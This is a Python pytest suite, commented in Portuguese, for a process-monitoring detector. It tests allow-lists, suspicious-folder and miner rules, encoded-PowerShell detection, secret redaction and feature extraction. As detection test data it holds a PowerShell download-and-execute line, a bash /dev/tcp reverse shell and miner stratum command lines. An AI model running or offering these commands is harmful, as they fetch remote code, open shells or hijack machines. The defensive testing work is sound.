"""Lote 2: identidade forte, corpus FP/FN de regras, redação, features v2, coletor.

Corpus permanente (melhoria 15): app legítimo de AppData não alerta; impostor
com o mesmo nome fora da pasta esperada alerta; PowerShell codificado em
qualquer abreviação e minerador em stratum+ssl não escapam; segredo de cmdline
não persiste no detail.
"""
import hashlib
import math
import os

import pytest

from orcs import collector, features, identity, rules
from orcs.collector import ProcInfo

REMOTE = [("ESTABLISHED", "192.168.0.10", 50000, "203.0.113.10", 443)]
LOOPBACK = [("ESTABLISHED", "127.0.0.1", 50000, "127.0.0.1", 8080)]


def proc(**kw):
    base = dict(pid=1, name="app.exe", exe=r"C:\Program Files\app\app.exe",
                cmdline="app.exe", username="u", cpu=1.0, mem_pct=0.5,
                n_conns=1, n_remote_ips=1, n_threads=4, remote_ports=[443],
                age_s=5000.0, conns=list(REMOTE))
    base.update(kw)
    return ProcInfo(**base)


def rule_names(p):
    return {f.rule for f in rules.evaluate(p)}


# ---------------------------------------------------------------- identidade
def test_normalize_allow_entry_formats():
    assert identity.normalize_allow_entry(" Discord.EXE ") == "discord.exe"
    assert identity.normalize_allow_entry(r"path:C:\Users\Ana\AppData\Local\Discord\Discord.exe") == \
        "path:c:/users/ana/appdata/local/discord/discord.exe"
    assert identity.normalize_allow_entry("path:/usr/bin/../bin/git") == "path:/usr/bin/git"
    assert identity.normalize_allow_entry("SHA256:" + "AB" * 32) == "sha256:" + "ab" * 32
    assert identity.normalize_allow_entry("/usr/bin/git") == "path:/usr/bin/git"
    for bad in ("", "  ", "sha256:xyz", "sha256:" + "a" * 63, "path:relative/app.exe",
                "md5:" + "a" * 32):
        with pytest.raises(ValueError):
            identity.normalize_allow_entry(bad)


def test_allow_by_name_is_legacy_and_weak():
    # Nome casa qualquer caminho: é a compatibilidade legada, documentada como fraca.
    impostor = proc(name="discord.exe", exe=r"C:\Users\Ana\Downloads\discord.exe")
    assert identity.is_allowed(impostor, {"discord.exe"})
    # Entrada forte NÃO revoga a legada: qualquer entrada que casar permite.
    assert identity.is_allowed(impostor, {
        "discord.exe", r"path:C:\Users\Ana\AppData\Local\Discord\app-1.0\Discord.exe"})
    # Sem a entrada por nome, só o caminho exato permite.
    legit = proc(name="Discord.exe",
                 exe=r"C:\Users\Ana\AppData\Local\Discord\app-1.0\Discord.exe")
    strong = {r"path:c:\users\ana\appdata\local\discord\app-1.0\discord.exe"}
    assert identity.is_allowed(legit, strong)
    assert not identity.is_allowed(impostor, strong)


def test_allow_by_sha256_and_failure_is_negative(tmp_path):
    exe = tmp_path / "app.bin"
    exe.write_bytes(b"binario legitimo")
    digest = hashlib.sha256(b"binario legitimo").hexdigest()
    p = proc(name="app.bin", exe=str(exe))
    assert identity.exe_sha256(str(exe)) == digest
    assert identity.is_allowed(p, {"sha256:" + digest})
    assert not identity.is_allowed(p, {"sha256:" + "0" * 64})
    # Arquivo trocado (mesmo tamanho, mtime novo): cache não pode servir o hash velho.
    exe.write_bytes(b"binario MALICIOS")
    st = exe.stat()
    os.utime(exe, ns=(st.st_atime_ns, st.st_mtime_ns + 1_000_000))
    assert not identity.is_allowed(p, {"sha256:" + digest})
    # Ausente/apagado/ilegível: negativo, sem exceção.
    assert identity.exe_sha256(str(tmp_path / "sumiu.bin")) is None
    assert identity.exe_sha256(str(exe) + " (deleted)") is None
    assert not identity.is_allowed(proc(exe=""), {"sha256:" + digest})
    assert not identity.is_allowed(p, {"sha256:inválido", "", "path:relative"})
    assert not identity.is_allowed(p, set())


def test_process_identity_distinguishes_pid_reuse():
    a = proc(pid=42, create_time=100.0, ppid=7)
    b = proc(pid=42, create_time=200.0, ppid=7)
    ia, ib = identity.process_identity(a), identity.process_identity(b)
    assert ia.key() != ib.key()
    assert ia.ppid == 7 and ia.as_dict()["exe"].endswith("app.exe")


# ------------------------------------------------- FP: apps legítimos AppData
KNOWN_APPS = [
    ("Discord.exe", r"C:\Users\Ana\AppData\Local\Discord\app-1.0.9016\Discord.exe"),
    ("Discord.exe", r"C:\Users\Ana\AppData\Local\DiscordPTB\app-1.0\Discord.exe"),
    ("Teams.exe", r"C:\Users\Ana\AppData\Local\Microsoft\Teams\current\Teams.exe"),
    ("Zoom.exe", r"C:\Users\Ana\AppData\Roaming\Zoom\bin\Zoom.exe"),
    ("Slack.exe", r"C:\Users\Ana\AppData\Local\slack\app-4.36.140\slack.exe"),
    ("Spotify.exe", r"C:\Users\Ana\AppData\Roaming\Spotify\Spotify.exe"),
    ("Telegram.exe", r"C:\Users\Ana\AppData\Roaming\Telegram Desktop\Telegram.exe"),
    ("Code.exe", r"C:\Users\Ana\AppData\Local\Programs\Microsoft VS Code\Code.exe"),
]


@pytest.mark.parametrize("name,exe", KNOWN_APPS)
def test_known_appdata_apps_do_not_alert(name, exe):
    assert "exec_em_pasta_suspeita" not in rule_names(proc(name=name, exe=exe))


IMPOSTORS = [
    ("Discord.exe", r"C:\Users\Ana\Downloads\Discord.exe"),
    ("Discord.exe", r"C:\Users\Ana\AppData\Roaming\Discord\Discord.exe"),
    ("Zoom.exe", r"C:\Users\Ana\AppData\Local\Temp\Zoom.exe"),
    ("Teams.exe", r"C:\Users\Ana\AppData\Roaming\Microsoft\Teams\Teams.exe"),
    ("evil.exe", r"C:\Users\Ana\AppData\Roaming\Zoom\bin\evil.exe"),
    ("svchost.exe", r"C:\Users\Ana\AppData\Roaming\svchost.exe"),
    ("update.exe", r"C:\Users\Ana\AppData\Local\Temp\update.exe"),
    ("setup.exe", r"C:\Users\Ana\Downloads\setup.exe"),
    ("x", "/tmp/.cache/x"),
    ("x", "/home/ana/Downloads/x"),
]


@pytest.mark.parametrize("name,exe", IMPOSTORS)
def test_impostors_and_generic_in_suspicious_dirs_alert(name, exe):
    assert "exec_em_pasta_suspeita" in rule_names(proc(name=name, exe=exe))


def test_localhost_alone_is_not_network_for_suspicious_dir():
    p = proc(name="x.exe", exe=r"C:\Users\Ana\AppData\Local\Temp\x.exe",
             conns=list(LOOPBACK), n_conns=1, n_remote_ips=0, remote_ports=[8080])
    assert "exec_em_pasta_suspeita" not in rule_names(p)
    p.conns = LOOPBACK + REMOTE
    assert "exec_em_pasta_suspeita" in rule_names(p)
    # Sem detalhe de conexões, o contador de IPs remotos decide.
    p2 = proc(name="x", exe="/tmp/x", conns=[], n_conns=3, n_remote_ips=0)
    assert "exec_em_pasta_suspeita" not in rule_names(p2)
    p2.n_remote_ips = 1
    assert "exec_em_pasta_suspeita" in rule_names(p2)


def test_known_app_on_suspicious_port_still_alerts_by_port():
    p = proc(name="Zoom.exe", exe=r"C:\Users\Ana\AppData\Roaming\Zoom\bin\Zoom.exe",
             remote_ports=[4444],
             conns=[("ESTABLISHED", "192.168.0.10", 50000, "203.0.113.10", 4444)])
    names = rule_names(p)
    assert "porta_suspeita" in names and "exec_em_pasta_suspeita" not in names


# ------------------------------------------------------- FN: comando codificado
ENCODED_POSITIVE = [
    "powershell -e SQBFAFgA",
    "powershell.exe -ec SQBFAFgA",
    "PowerShell.EXE -ENC 'SQBFAFgA'",
    'pwsh -EncodedCommand "SQBFAFgA"',
    "powershell -EncodedCommand:SQBFAFgA",
    "powershell -enc=SQBFAFgA",
    '"powershell" "-e" "SQBFAFgA"',
    "powershell -NoProfile -WindowStyle Hidden -e SQBFAFgA",
    "powershell -Command \"[Convert]::FromBase64String('aGVsbG8=')\"",
    "powershell -c iex (New-Object Net.WebClient).DownloadString('http://x')",
    "cmd /c powershell -e SQBFAFgA",
]

ENCODED_NEGATIVE = [
    "grep -e padrao arquivo.txt",
    "git commit -e -m mensagem",
    "sed -e 's/a/b/' arquivo",
    "powershell -ExecutionPolicy Bypass -File script.ps1",
    "powershell -Command Get-Date",
    "pwsh -File build.ps1 -Configuration Release",
]


@pytest.mark.parametrize("cmd", ENCODED_POSITIVE)
def test_encoded_command_variants_detected(cmd):
    assert "comando_ofuscado" in rule_names(proc(cmdline=cmd, conns=[], n_conns=0,
                                                n_remote_ips=0, remote_ports=[]))


@pytest.mark.parametrize("cmd", ENCODED_NEGATIVE)
def test_encoded_command_lookalikes_do_not_alert(cmd):
    assert "comando_ofuscado" not in rule_names(proc(cmdline=cmd, conns=[], n_conns=0,
                                                     n_remote_ips=0, remote_ports=[]))


# ------------------------------------------------------------ FN: mineradores
MINER_POSITIVE = [
    "xmrig -o stratum+tcp://pool.exemplo:3333",
    "app -o stratum+ssl://pool.exemplo:443",
    "app -o stratum+tls://pool.exemplo:443",
    "app --url stratum://pool.exemplo:3333",
    "cpuminer -a scrypt -o pool",
    "lolminer --algo ETHASH --pool pool",
    "nicehash miner",
]


@pytest.mark.parametrize("cmd", MINER_POSITIVE)
def test_miner_variants_detected(cmd):
    assert "possivel_minerador" in rule_names(proc(cmdline=cmd, conns=[], n_conns=0,
                                                   n_remote_ips=0, remote_ports=[]))


def test_miner_by_process_name():
    assert "possivel_minerador" in rule_names(proc(name="xmrig", exe="/usr/bin/xmrig",
                                                   cmdline="xmrig", conns=[], n_conns=0,
                                                   n_remote_ips=0, remote_ports=[]))


# ------------------------------------------------------------- redação detail
def test_detail_redacts_secrets_but_rule_still_fires():
    secret = "segredo-super-secreto-123"
    cases = [
        f"xmrig -o stratum+ssl://pool --token {secret}",
        f"powershell -e {'A' * 80} -password {secret}",
        f"bash -i >& /dev/tcp/203.0.113.10/4444 --api_key={secret}",
        f"xmrig -o stratum+tcp://usuario:{secret}@pool.exemplo:3333",
    ]
    for cmd in cases:
        findings = rules.evaluate(proc(cmdline=cmd))
        assert findings, cmd
        for f in findings:
            assert secret not in f.detail, (cmd, f)
            assert "A" * 80 not in f.detail


def test_redact_secrets_shapes():
    out = rules.redact_secrets(
        "app --password=hunter2 token: abc123 Authorization: Bearer abcdefgh12345678 "
        "ghp_" + "x" * 30 + " senha=minhasenha normal=visivel")
    for leaked in ("hunter2", "abc123", "abcdefgh12345678", "ghp_", "minhasenha"):
        assert leaked not in out
    assert "normal=visivel" in out


# ------------------------------------------------------------------- coletor
def test_cmdline_head_tail_keeps_pattern_at_the_end():
    cmd = "app " + "x" * 6000 + " -o stratum+ssl://pool.exemplo:443"
    cut = collector.truncate_cmdline(cmd)
    assert len(cut) <= collector.CMDLINE_MAX
    assert cut.startswith("app ") and "stratum+ssl" in cut
    assert "possivel_minerador" in rule_names(proc(cmdline=cut, conns=[], n_conns=0,
                                                   n_remote_ips=0, remote_ports=[]))
    assert collector.truncate_cmdline("curto") == "curto"


def _info(**kw):
    base = dict(pid=9, name="app", exe="/usr/bin/app", cmdline=["app", "-x"],
                username="ana", cpu_percent=1.0, memory_percent=0.5,
                num_threads=2, create_time=1000.0, ppid=42)
    base.update(kw)
    return base


def test_collector_ppid_and_access_denied_flag():
    p = collector._proc_from_info(_info(), [], now=2000.0)
    assert p.ppid == 42 and p.access_denied is False and p.cmdline == "app -x"
    # None = psutil negou aquele atributo; entra sinalizado, não some nem finge vazio.
    denied = collector._proc_from_info(_info(exe=None, cmdline=None, username=None), [], now=2000.0)
    assert denied.access_denied is True and denied.exe == "" and denied.ppid == 42
    # Vazio de verdade (thread de kernel) não é negação.
    kernel = collector._proc_from_info(_info(exe="", cmdline=[], username="root"), [], now=2000.0)
    assert kernel.access_denied is False
    # ProcInfo antigo, sem os campos novos, continua construível (defaults).
    old = ProcInfo(pid=1, name="a", exe="", cmdline="", username="", cpu=0, mem_pct=0,
                   n_conns=0, n_remote_ips=0, n_threads=0)
    assert old.ppid is None and old.access_denied is False


def test_snapshot_includes_ppid():
    me = [p for p in collector.snapshot_processes() if p.pid == os.getpid()]
    assert me and me[0].ppid == os.getppid()


# ------------------------------------------------------------------ features
def test_feature_schema_versioning_refuses_old_model_meta():
    assert features.FEATURE_META == {
        "feature_schema_version": features.FEATURE_SCHEMA_VERSION,
        "feature_names": features.FEATURE_NAMES}
    assert features.is_compatible_meta(dict(features.FEATURE_META))
    for old in (None, {}, {"threshold": -0.1},
                {"feature_schema_version": 1, "feature_names": features.FEATURE_NAMES},
                {"feature_schema_version": features.FEATURE_SCHEMA_VERSION,
                 "feature_names": list(reversed(features.FEATURE_NAMES))}):
        assert not features.is_compatible_meta(old)
        with pytest.raises(features.FeatureSchemaError):
            features.require_compatible_meta(old)
    features.require_compatible_meta(dict(features.FEATURE_META))   # não levanta


def test_features_bounded_and_same_dimensionality():
    v = features.vectorize(proc(cpu=10**9, mem_pct=10**9, n_conns=10**9,
                                n_remote_ips=10**9, n_threads=10**9,
                                age_s=10**12, cmdline="x" * 100000, name="qzxjkvw"))
    assert len(v) == len(features.FEATURE_NAMES) == 10
    assert all(math.isfinite(x) for x in v)
    assert v[0] == pytest.approx(math.log1p(400))
    assert features.matrix([proc(), proc()]).shape == (2, 10)
    assert features.matrix([]).shape == (0, 10)


def test_short_lived_legit_process_is_dampened():
    cmd = "git " + " ".join(f"--flag{i}=valor" for i in range(60))
    young = features.vectorize(proc(name="git", exe="/usr/bin/git", cmdline=cmd, age_s=3))
    old = features.vectorize(proc(name="git", exe="/usr/bin/git", cmdline=cmd, age_s=86400))
    idx = {n: i for i, n in enumerate(features.FEATURE_NAMES)}
    assert young[idx["cmd_len"]] < old[idx["cmd_len"]]
    assert young[idx["cmd_len"]] <= math.log1p(200)
    # Idade com piso: 1s e 60s são igualmente "novo"; sem gradiente p/ anomalia.
    a = features.vectorize(proc(age_s=1))[idx["log_age"]]
    b = features.vectorize(proc(age_s=60))[idx["log_age"]]
    assert a == b
    # Entropia do nome também amortecida no jovem.
    y = features.vectorize(proc(name="qzxjkvbnmp", age_s=3))[idx["name_entropy"]]
    o = features.vectorize(proc(name="qzxjkvbnmp", age_s=86400))[idx["name_entropy"]]
    assert y <= 2.75 < o


def test_features_suspicious_dir_matches_rule_exemption():
    idx = features.FEATURE_NAMES.index("in_suspicious_dir")
    zoom = proc(name="Zoom.exe", exe=r"C:\Users\Ana\AppData\Roaming\Zoom\bin\Zoom.exe")
    impostor = proc(name="Zoom.exe", exe=r"C:\Users\Ana\Downloads\Zoom.exe")
    assert features.vectorize(zoom)[idx] == 0.0
    assert features.vectorize(impostor)[idx] == 1.0
